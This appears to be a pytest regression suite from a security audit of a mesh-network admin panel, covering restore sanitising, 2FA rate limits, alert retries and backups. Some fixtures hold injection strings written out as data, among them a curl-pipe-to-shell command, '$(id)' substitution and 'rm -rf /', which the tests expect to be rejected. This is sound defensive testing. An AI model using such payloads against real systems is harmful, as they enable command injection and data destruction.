"""Регрессии по аудиту 2026-12-20 (часть A): восстановление, алерты, step-up,
перенос агента, CSR под замком, автобэкап, лог сборки политики."""

import asyncio
import json
import logging
import os
import threading
import time
from collections import OrderedDict
from contextlib import suppress
from datetime import datetime, timedelta, timezone
from types import SimpleNamespace

import pytest
from cryptography.hazmat.primitives import serialization
from httpx import ASGITransport, AsyncClient

from app import alerts, autobackup, backup, ratelimit, settings_store, totp
from app.config import Settings
from tests.conftest import ADMIN_PASSWORD

LOGIN = {"username": "admin", "password": ADMIN_PASSWORD}
COUNTER = 1_700_000_000 // 30


# --- 1. восстановление: tailscale_version и другие ключи из архива -----------


def test_restore_drops_a_tailscale_version_that_is_not_a_version():
    from app.restore_panel import _sanitize_setting

    assert _sanitize_setting("tailscale_version", "1.104.7") == "1.104.7"
    assert _sanitize_setting("tailscale_version", "") == ""
    for bad in ("1.2.3; curl https://x.example | sh", "1.2.3\n$(id)", "latest", "1.2"):
        assert _sanitize_setting("tailscale_version", bad) is None, bad


async def test_tailscale_version_from_db_must_look_like_a_version(session):
    st = Settings(tailscale_version="1.98.8")
    await settings_store._set_raw(session, settings_store.TS_VERSION_KEY, "1.2.3'; id; '")
    assert await settings_store.get_tailscale_version(session, st) == "1.98.8"
    await settings_store._set_raw(session, settings_store.TS_VERSION_KEY, " 1.90.1 ")
    assert await settings_store.get_tailscale_version(session, st) == "1.90.1"


def test_restore_checks_agent_state_alert_text_and_skips_join_scripts(tmp_path):
    from app.restore_panel import _read_panel_dump

    agents = {
        "7": {
            "token": "good_Token-1",
            "routes": ["10.0.0.0/24", "10.1.0.0/24\nupdate=999", "nope"],
            "use_exit": "100.64.0.1",
            "exit": True,
        },
        "8": {"token": "x'; rm -rf /; '", "use_exit": "1.2.3.4\nroutes=0.0.0.0/0"},
    }
    alerts_cfg = {"telegram_token": "fixture-token", "telegram_chat": "1\nwebhook=https://x.example"}
    dump = {"app_settings": [
        {"key": "node_agent", "value": json.dumps(agents)},
        {"key": "alerts", "value": json.dumps(alerts_cfg)},
        {"key": "join_scripts", "value": json.dumps({"t": {"script": "id", "expires_at": "9999"}})},
        {"key": "tailscale_version", "value": "1.2.3;id"},
        {"key": "company_name", "value": "Fixture Co"},
    ]}
    path = tmp_path / "panel.json"
    path.write_text(json.dumps(dump), encoding="utf-8")

    data = _read_panel_dump(str(path))
    rows = {r["key"]: r["value"] for r in data["app_settings"]}
    assert set(rows) == {"node_agent", "alerts", "company_name"}
    got = json.loads(rows["node_agent"])
    assert got["7"] == {
        "token": "good_Token-1", "routes": ["10.0.0.0/24"], "use_exit": "100.64.0.1", "exit": True,
    }
    assert "token" not in got["8"] and "use_exit" not in got["8"]
    got_alerts = json.loads(rows["alerts"])
    assert got_alerts["telegram_token"] == "fixture-token" and got_alerts["telegram_chat"] == ""


# --- 2. маскированный токен и смена адреса Bot API ---------------------------


async def _admin_headers(client) -> dict:
    r = await client.post("/api/auth/login", json=LOGIN)
    return {"Authorization": f"Bearer {r.json()['access_token']}"}


@pytest.mark.usefixtures("stepped_up")
async def test_masked_bot_token_cannot_follow_a_new_api_address(client):
    h = await _admin_headers(client)
    body = {"telegram_token": "123456:fixture-token", "telegram_chat": "fixture-chat",
            "telegram_api": "", "webhook": ""}
    try:
        r = await client.put("/api/alerts", headers=h, json=body)
        assert r.status_code == 200, r.text
        masked = r.json()["telegram_token"]
        assert masked.startswith("...") and "fixture" not in masked
        # обычное сохранение маской при том же адресе работает как раньше
        r = await client.put("/api/alerts", headers=h, json={**body, "telegram_token": masked})
        assert r.status_code == 200 and r.json()["enabled"] is True
        # маска + новый адрес API: токен на чужой адрес не уходит
        r = await client.put("/api/alerts", headers=h, json={
            **body, "telegram_token": masked, "telegram_api": "https://tg.example.com",
        })
        assert r.status_code == 400
        assert "заново" in r.json()["detail"]
    finally:
        await client.put("/api/alerts", headers=h, json={
            "telegram_token": "", "telegram_chat": "", "telegram_api": "", "webhook": "",
        })


# --- 3. повтор алертов, которые не принял ни один канал ----------------------


def _flaky_send(monkeypatch, fail: list[bool]) -> list[str]:
    attempts: list[str] = []

    async def fake_cfg(*a, **k):
        return {"webhook": "https://hook.example"}

    async def fake_send(cfg, text, link=None):
        attempts.append(text)
        return ["Webhook: HTTP 502"] if fail[0] else []

    monkeypatch.setattr(settings_store, "get_alert_config", fake_cfg)
    monkeypatch.setattr(alerts, "send_alert", fake_send)
    return attempts


async def test_headscale_down_alert_is_retried_when_no_channel_accepted_it(session, monkeypatch):
    fail = [True]
    attempts = _flaky_send(monkeypatch, fail)
    monkeypatch.setattr(alerts, "_hs_up", None)
    monkeypatch.setattr(alerts, "_hs_fail_streak", 0)
    monkeypatch.setattr(alerts, "_hs_down_since", None)
    st = Settings(node_down_misses=1)

    assert await alerts.reconcile_selfcheck(session, st, True) is None
    assert await alerts.reconcile_selfcheck(session, st, False) is None  # не ушло
    fail[0] = False
    assert "недоступен" in (await alerts.reconcile_selfcheck(session, st, False) or "")
    assert await alerts.reconcile_selfcheck(session, st, False) is None  # уже отчитались
    assert len(attempts) == 2
    assert "снова доступен" in (await alerts.reconcile_selfcheck(session, st, True) or "")


@pytest.mark.parametrize("nodes", [1, 2])
async def test_silent_agent_alert_is_retried_when_no_channel_accepted_it(
    session, monkeypatch, nodes,
):
    fail = [True]
    attempts = _flaky_send(monkeypatch, fail)
    monkeypatch.setattr(alerts, "_STARTED", datetime(2000, 1, 1, tzinfo=timezone.utc))
    monkeypatch.setattr(alerts, "_agent_silent", set())
    stale = (datetime.now(timezone.utc) - timedelta(minutes=30)).isoformat()
    ids = [str(i) for i in range(1, nodes + 1)]
    agents = {i: {"last_poll": stale, "last_applied": stale} for i in ids}
    names = {i: f"srv-{i}" for i in ids}
    online = {i: True for i in ids}
    st = Settings(agent_silent_minutes=10)

    await alerts.reconcile_agents(session, st, agents, names, online)
    assert len(attempts) == 1 and not alerts._agent_silent  # пачка - одним сообщением
    fail[0] = False
    await alerts.reconcile_agents(session, st, agents, names, online)
    assert alerts._agent_silent == set(ids)
    sent = len(attempts)
    await alerts.reconcile_agents(session, st, agents, names, online)
    assert len(attempts) == sent  # после доставки не повторяем


# --- 4-5. step-up: лимит по /64, bcrypt вне event loop, код 2FA при смене пароля


@pytest.fixture
async def auth_client(session_factory, monkeypatch):
    from app.bootstrap import ensure_admin
    from app.config import get_settings
    from app.main import create_app

    monkeypatch.setattr(ratelimit, "_failures", OrderedDict())
    monkeypatch.setattr(totp, "time", SimpleNamespace(time=lambda: 1_700_000_000))
    monkeypatch.setattr(totp, "random_secret", lambda: "GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ")
    app = create_app()
    app.state.session_factory = session_factory
    await ensure_admin(session_factory, get_settings())
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as c:
        yield c
    await app.state.engine.dispose()


async def test_stepup_limit_counts_an_ipv6_64_as_one_source(auth_client, monkeypatch):
    from app.api import auth as auth_api

    h = await _admin_headers(auth_client)
    monkeypatch.setattr(ratelimit, "MAX_FAILURES", 2)
    addresses = iter(f"2001:db8:1:2::{i}" for i in range(1, 100))
    monkeypatch.setattr(auth_api, "client_ip", lambda request: next(addresses))
    wrong = {"password": "fixture-wrong-password"}
    for _ in range(2):
        r = await auth_client.post("/api/auth/2fa/setup", json=wrong, headers=h)
        assert r.status_code == 400
    r = await auth_client.post("/api/auth/2fa/setup", json=wrong, headers=h)
    assert r.status_code == 429


async def test_stepup_bcrypt_runs_outside_the_event_loop(auth_client, monkeypatch):
    from app.api import auth as auth_api

    h = await _admin_headers(auth_client)
    loop_thread = threading.get_ident()
    seen: list[int] = []
    real_verify, real_hash = auth_api.verify_password, auth_api.hash_password

    def verify(*a):
        seen.append(threading.get_ident())
        return real_verify(*a)

    def hash_(*a):
        seen.append(threading.get_ident())
        return real_hash(*a)

    monkeypatch.setattr(auth_api, "verify_password", verify)
    monkeypatch.setattr(auth_api, "hash_password", hash_)
    r = await auth_client.post("/api/auth/password", headers=h, json={
        "current_password": ADMIN_PASSWORD, "new_password": "fixture-new-password",
    })
    assert r.status_code == 200
    assert len(seen) == 2 and loop_thread not in seen


async def test_password_change_with_2fa_requires_a_one_time_code(auth_client):
    h = await _admin_headers(auth_client)
    secret = (await auth_client.post(
        "/api/auth/2fa/setup", json={"password": ADMIN_PASSWORD}, headers=h,
    )).json()["secret"]
    enabled = await auth_client.post("/api/auth/2fa/enable", headers=h, json={
        "password": ADMIN_PASSWORD, "otp": totp._hotp(secret, COUNTER - 1),
    })
    assert enabled.status_code == 200
    h = {"Authorization": f"Bearer {enabled.json()['access_token']}"}

    change = {"current_password": ADMIN_PASSWORD, "new_password": "fixture-new-password"}
    r = await auth_client.post("/api/auth/password", headers=h, json=change)
    assert r.status_code == 400 and r.json()["detail"] == "otp_required"
    valid = {totp._hotp(secret, COUNTER + d) for d in (-1, 0, 1)}
    wrong = next(f"{n:06d}" for n in range(4) if f"{n:06d}" not in valid)
    r = await auth_client.post("/api/auth/password", headers=h, json={**change, "otp": wrong})
    assert r.status_code == 400 and r.json()["detail"] != "otp_required"
    # пароль не сменился: вход старым паролем доходит до проверки кода
    # (код включения уже списан, поэтому 2fa_invalid, а не неверный пароль)
    r = await auth_client.post("/api/auth/login", json={
        **LOGIN, "otp": totp._hotp(secret, COUNTER - 1),
    })
    assert r.status_code == 401 and r.json()["detail"] == "2fa_invalid"

    code = totp._hotp(secret, COUNTER)
    r = await auth_client.post("/api/auth/password", headers=h, json={**change, "otp": code})
    assert r.status_code == 200, r.text
    h2 = {"Authorization": f"Bearer {r.json()['access_token']}"}
    assert (await auth_client.get("/api/auth/me", headers=h2)).status_code == 200
    assert (await auth_client.get("/api/auth/me", headers=h)).status_code == 401
    # тот же код второй раз не проходит
    again = {"current_password": "fixture-new-password", "new_password": "fixture-third-password",
             "otp": code}
    r = await auth_client.post("/api/auth/password", headers=h2, json=again)
    assert r.status_code == 400


async def test_2fa_codes_are_limited_per_account_not_only_per_source(auth_client, monkeypatch):
    """Регрессия (аудит 2): тот, кто знает пароль, перебирал код 2FA с каждой /64
    своего префикса - счетчик был только на источник."""
    from app.api import auth as auth_api

    h = await _admin_headers(auth_client)
    secret = (await auth_client.post(
        "/api/auth/2fa/setup", json={"password": ADMIN_PASSWORD}, headers=h,
    )).json()["secret"]
    enabled = await auth_client.post("/api/auth/2fa/enable", headers=h, json={
        "password": ADMIN_PASSWORD, "otp": totp._hotp(secret, COUNTER - 1),
    })
    assert enabled.status_code == 200
    h = {"Authorization": f"Bearer {enabled.json()['access_token']}"}
    sent: list[str] = []

    async def alert(session, settings, text):
        sent.append(text)

    monkeypatch.setattr(auth_api.alerts, "security_alert", alert)
    monkeypatch.setattr(ratelimit, "MAX_FAILURES", 3)
    nets = iter(f"2001:db8:{i:x}::1" for i in range(1, 100))
    monkeypatch.setattr(auth_api, "client_ip", lambda request: next(nets))
    valid = {totp._hotp(secret, COUNTER + d) for d in (-1, 0, 1)}
    wrong = next(f"{n:06d}" for n in range(9) if f"{n:06d}" not in valid)
    for _ in range(3):
        r = await auth_client.post("/api/auth/login", json={**LOGIN, "otp": wrong})
        assert r.status_code == 401 and r.json()["detail"] == "2fa_invalid"
    assert len(sent) == 1 and "2FA" in sent[0]
    # даже верный код с нового адреса не принимается, пока действует блокировка
    r = await auth_client.post("/api/auth/login", json={**LOGIN, "otp": totp._hotp(secret, COUNTER)})
    assert r.status_code == 429


# --- 6. перенос записи агента на новый id не теряет рабочий токен ------------


async def test_reconnect_keeps_the_installed_agent_token(session):
    await settings_store.set_agent_all(session, {
        "7": {"token": "old-tok", "token_at": "t0", "last_poll": "p", "last_applied": "a",
              "script": "s", "release": 3, "routes": ["10.0.0.0/24"]},
        # карточку новой ноды успели открыть: GET выдал ей свой токен
        "42": {"token": "new-tok", "token_at": "t1", "routes": ["10.1.0.0/24"]},
    })
    await settings_store._repoint_node_id(session, "7", "42")
    agents = await settings_store.get_agent_all(session)
    assert "7" not in agents
    assert agents["42"]["token"] == "old-tok" and agents["42"]["token_at"] == "t0"
    assert agents["42"]["last_applied"] == "a" and agents["42"]["release"] == 3
    assert agents["42"]["routes"] == ["10.1.0.0/24"]  # желаемое состояние новой ноды
    assert (await settings_store.get_agent_by_token(session, "old-tok"))[0] == "42"
    assert await settings_store.get_agent_by_token(session, "new-tok") is None


async def test_reconnect_without_an_old_token_keeps_the_new_one(session):
    await settings_store.set_agent_all(session, {
        "7": {"routes": ["10.0.0.0/24"]}, "42": {"token": "new-tok", "token_at": "t1"},
    })
    await settings_store._repoint_node_id(session, "7", "42")
    agents = await settings_store.get_agent_all(session)
    assert agents["42"] == {"routes": ["10.0.0.0/24"], "token": "new-tok", "token_at": "t1"}


async def test_agent_never_gets_unsafe_stored_routes(session):
    """Маршрут, сохраненный до проверок или из архива, агенту не уходит, если он
    ведет в меш (v4/v6), слишком широкий или не в формате сети."""
    from app.api import agent as agent_api

    cfg = {"routes": [
        "10.0.0.0/24", "100.64.0.7/32", "fd7a:115c:a1e0::5/128", "0.0.0.0/0",
        "127.0.0.1/32", "not-a-net", "10.1.0.0/24\nexit=true",
    ]}
    assert await agent_api._wanted_routes(session, "7", cfg) == ["10.0.0.0/24"]


# --- 7. CSR: запрос в headscale не под замком настроек ------------------------


def _csr_pem(name: str) -> bytes:
    from tests.test_certs import _csr

    return _csr(name, encoding=serialization.Encoding.PEM)


async def test_csr_checks_headscale_outside_the_settings_lock(client, monkeypatch):
    from app.api import agent as agent_api

    name = "lock-free.mesh"
    factory = client._transport.app.state.session_factory
    async with factory() as s:
        await settings_store.set_agent_all(s, {"7": {"token": "tok-lock-free"}})
        await settings_store.set_dns_records(s, [{"name": name, "node_id": "7", "cert": True}])
    held: list[bool] = []

    async def node_gone(node_id):
        held.append(settings_store._held.get())
        return False

    monkeypatch.setattr(agent_api, "_node_gone", node_gone)
    r = await client.post(f"/agent/tok-lock-free/csr?name={name}", content=_csr_pem(name))
    assert r.status_code == 200, r.text
    assert held == [False]


async def test_csr_is_refused_if_the_token_moved_to_another_node_meanwhile(client):
    name = "moved.mesh"
    factory = client._transport.app.state.session_factory
    async with factory() as s:
        await settings_store.set_agent_all(s, {"7": {"token": "tok-moving"}})
        await settings_store.set_dns_records(s, [{"name": name, "node_id": "7", "cert": True}])

    async def body():
        yield _csr_pem(name)
        async with factory() as s:
            await settings_store.set_agent_all(s, {"8": {"token": "tok-moving"}})
            await settings_store.set_dns_records(s, [{"name": name, "node_id": "8", "cert": True}])

    r = await client.post(f"/agent/tok-moving/csr?name={name}", content=body())
    assert r.status_code == 409


# --- 8. автобэкап: интервал переживает рестарт, сбой настроек дает алерт ------


def _archive(data_dir, age_s: float) -> None:
    d = data_dir / "backups"
    d.mkdir(parents=True, exist_ok=True)
    path = d / "noderoost-backup-20260101-000000.tar.gz"
    path.write_bytes(b"x")
    ts = time.time() - age_s
    os.utime(path, (ts, ts))


async def test_last_backup_time_is_taken_from_the_newest_archive(tmp_path):
    loop = asyncio.get_running_loop()
    st = Settings(data_dir=str(tmp_path))
    assert autobackup._last_attempt_from_disk(loop, st) is None
    _archive(tmp_path, 600)
    got = autobackup._last_attempt_from_disk(loop, st)
    assert got is not None and abs((loop.time() - got) - 600) < 30


async def test_restart_does_not_make_a_backup_before_the_interval(session_factory, tmp_path, monkeypatch):
    _archive(tmp_path, 600)
    read = asyncio.Event()
    writes = []

    async def get_config(*_):
        read.set()
        return {"interval_hours": 24, "keep": 3}

    async def write(*args):
        writes.append(args)
        return "backup.tar.gz", 1, []

    monkeypatch.setattr(settings_store, "get_backup_config", get_config)
    monkeypatch.setattr(backup, "write_backup", write)
    monkeypatch.setattr(autobackup, "_config_changed", asyncio.Event())
    monkeypatch.setattr(autobackup, "_START_DELAY", 0)
    task = asyncio.create_task(autobackup.backup_loop(session_factory, Settings(data_dir=str(tmp_path))))
    try:
        await asyncio.wait_for(read.wait(), timeout=1)
        await asyncio.sleep(0.05)
        assert writes == []
    finally:
        task.cancel()
        with suppress(asyncio.CancelledError):
            await task


async def test_unreadable_backup_config_raises_an_alert(session_factory, tmp_path, monkeypatch):
    sent: list[str] = []
    alerted = asyncio.Event()

    reads = []

    async def get_config(*_):
        reads.append(len(sent))
        raise RuntimeError("fixture db down")

    async def maybe_alert(_factory, _settings, text):
        sent.append(text)
        alerted.set()
        return True

    monkeypatch.setattr(settings_store, "get_backup_config", get_config)
    monkeypatch.setattr(alerts, "maybe_alert", maybe_alert)
    monkeypatch.setattr(autobackup, "_READ_RETRY", 0.01)
    monkeypatch.setattr(autobackup, "_last_ok", True)
    monkeypatch.setattr(autobackup, "_config_changed", asyncio.Event())
    monkeypatch.setattr(autobackup, "_START_DELAY", 0)
    task = asyncio.create_task(autobackup.backup_loop(session_factory, Settings(data_dir=str(tmp_path))))
    try:
        await asyncio.wait_for(alerted.wait(), timeout=1)
    finally:
        task.cancel()
        with suppress(asyncio.CancelledError):
            await task
    assert reads[:2] == [0, 0]  # первый сбой чтения - без тревоги
    assert len(sent) == 1 and "настройки" in sent[0] and "fixture db down" in sent[0]


# --- 9. брошенные временные файлы бэкапа --------------------------------------


def test_stale_staged_backup_files_are_removed_carefully(tmp_path):
    old = time.time() - 7200

    def make(name: str, age_ts: float | None = old):
        p = tmp_path / name
        p.write_bytes(b"secret")
        if age_ts is not None:
            os.utime(p, (age_ts, age_ts))
        return p

    stale = make(".noderoost-backup-abcd_123")
    fresh = make(".noderoost-backup-fresh123", None)
    other = make(".noderoost-backup-abc")  # не наш шаблон
    target = make("keep-me.txt")
    link = tmp_path / ".noderoost-backup-link1234"
    with suppress(OSError, NotImplementedError):
        link.symlink_to(target)
    folder = tmp_path / ".noderoost-backup-folder12"
    folder.mkdir()
    os.utime(folder, (old, old))

    assert backup.cleanup_staged(str(tmp_path)) == 1
    assert not stale.exists()
    assert fresh.exists() and other.exists() and target.exists() and folder.is_dir()


async def test_new_backup_sweeps_a_stale_staged_file(session_factory, tmp_path):
    from tests.test_backup import _fake_headscale

    _fake_headscale(tmp_path)
    stale = tmp_path / ".noderoost-backup-zzzz9999"
    stale.write_bytes(b"leftover")
    old = time.time() - 7200
    os.utime(stale, (old, old))
    path, _, problems = await backup.write_backup(session_factory, Settings(data_dir=str(tmp_path)), keep=2)
    assert not problems and os.path.exists(path)
    assert not stale.exists()
    assert not [p for p in os.listdir(tmp_path) if p.startswith(".noderoost-backup-")]


# --- 10. ошибка сборки политики попадает в лог ---------------------------------


async def test_policy_build_error_is_logged(session, monkeypatch, caplog):
    from app import policy_apply

    async def broken(*_a, **_k):
        raise RuntimeError("fixture broken rules")

    monkeypatch.setattr(settings_store, "get_acl_rules", broken)
    with caplog.at_level(logging.WARNING, logger=policy_apply.log.name):
        assert await policy_apply.build_policy(session, None, Settings(), nodes=[]) is None
    records = [r for r in caplog.records if r.name == policy_apply.log.name]
    assert records and records[0].exc_info is not None
